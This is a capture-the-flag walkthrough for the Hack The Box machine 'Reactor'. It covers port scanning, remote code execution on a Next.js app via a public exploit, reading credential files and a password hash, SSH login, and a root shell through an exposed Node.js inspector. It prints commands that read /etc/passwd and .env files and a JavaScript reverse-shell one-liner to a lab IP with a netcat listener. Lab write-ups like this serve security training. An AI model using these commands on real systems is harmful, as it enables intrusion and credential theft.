# Reactor

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Reactor/Images/rlogo.png" />

## Linux - Easy

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

The results from the scan:

```
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp
```

### Open ports:

- **22**/tcp - SSH
- **3000**/tcp - Web Server


- We look for virtual hosts on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://10.129.XXX.XXX/ \
     -H "Host: FUZZ.reactor.htb" \
     -ac
```


https://github.com/RavinduRathnayaka/CVE-2025-55182-PoC/tree/main


this got us working RCE.

We then found the reactor.db file which gave us the md5 hash.




RESULTS:

```

```


---- 

SUMMARY:

1. Initial Reconnaissance
Nmap scan showed only two open ports:

22/tcp – SSH (OpenSSH 9.6p1)

3000/tcp – a Next.js web application

text
sudo nmap -sC -sV -p- 10.129.1.86
The service on port 3000 returned HTTP headers indicating Next.js (X-Powered-By: Next.js).

2. Web Application Enumeration
Visiting http://10.129.1.86:3000 displayed a nuclear reactor monitoring dashboard.

The HTML contained client‑side JavaScript bundles and hinted at a SQLite database (reactor.db).

3. Remote Code Execution (RCE) via Next.js
A Python exploit script for CVE‑2025‑66478 (a Next.js Server Components RCE) was used.

The script sends a crafted multipart POST request with a malicious _prefix payload that executes arbitrary system commands.

Example command to read /etc/passwd:

bash
python3 cve-2025-66478.py http://10.129.1.86:3000 "cat /etc/passwd"
The exploit worked, returning command output directly in the script’s response.

4. Information Gathering with RCE
Listed the current directory (the web app root):

bash
python3 cve-2025-66478.py http://10.129.1.86:3000 "ls -la"
Found .env and reactor.db.

Read .env – obtained a SENSOR_API_KEY and the database path:

bash
python3 cve-2025-66478.py http://10.129.1.86:3000 "cat .env"
Dumped the SQLite database reactor.db:

bash
python3 cve-2025-66478.py http://10.129.1.86:3000 "cat reactor.db"
Extracted the users table containing:

Username: engineer

MD5 password hash: 39d97110eafe2a9a68639812cd271e8e

Cracked the MD5 hash (e.g., with hashcat or online lookup) to obtain the plaintext password.

5. SSH Access as engineer
Used the cracked password to SSH into the machine as the engineer user:

bash
ssh engineer@10.129.1.86
User flag location: /home/engineer/user.txt

6. Privilege Escalation to Root
From the engineer shell, enumeration revealed that the user was in the lxd group, but LXD installation failed.

A more promising vector: a Node.js worker process running as root with the --inspect flag bound to 127.0.0.1:9229:

text
root  1410  … /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
Verified the inspector endpoint:

bash
curl -s http://127.0.0.1:9229/json/list
Obtained a WebSocket URL and target ID.

Used node inspect localhost:9229 to attach to the debugger, then entered the REPL:

text
debug> repl
Inside the REPL, executed a JavaScript reverse shell using process.mainModule.require (because require was not directly available):

javascript
process.mainModule.require('child_process').execSync('bash -c "bash -i >& /dev/tcp/10.10.14.6/4444 0>&1"')
A netcat listener on Kali caught the connection, giving a root shell:

bash
nc -lvnp 4444
7. Capturing the Flags
User flag: cat /home/engineer/user.txt

Root flag: cat /root/root.txt

Tools & Payloads Used
nmap, curl, python3

Custom Next.js RCE exploit (CVE‑2025‑66478)

hashcat (or online MD5 cracker)

ssh, node, nc

Key Vulnerabilities
CVE‑2025‑66478 – Remote Code Execution in Next.js Server Components (allows command injection).

Exposed Node.js inspector on localhost:9229 running as root – allowed arbitrary JavaScript execution leading to root shell.
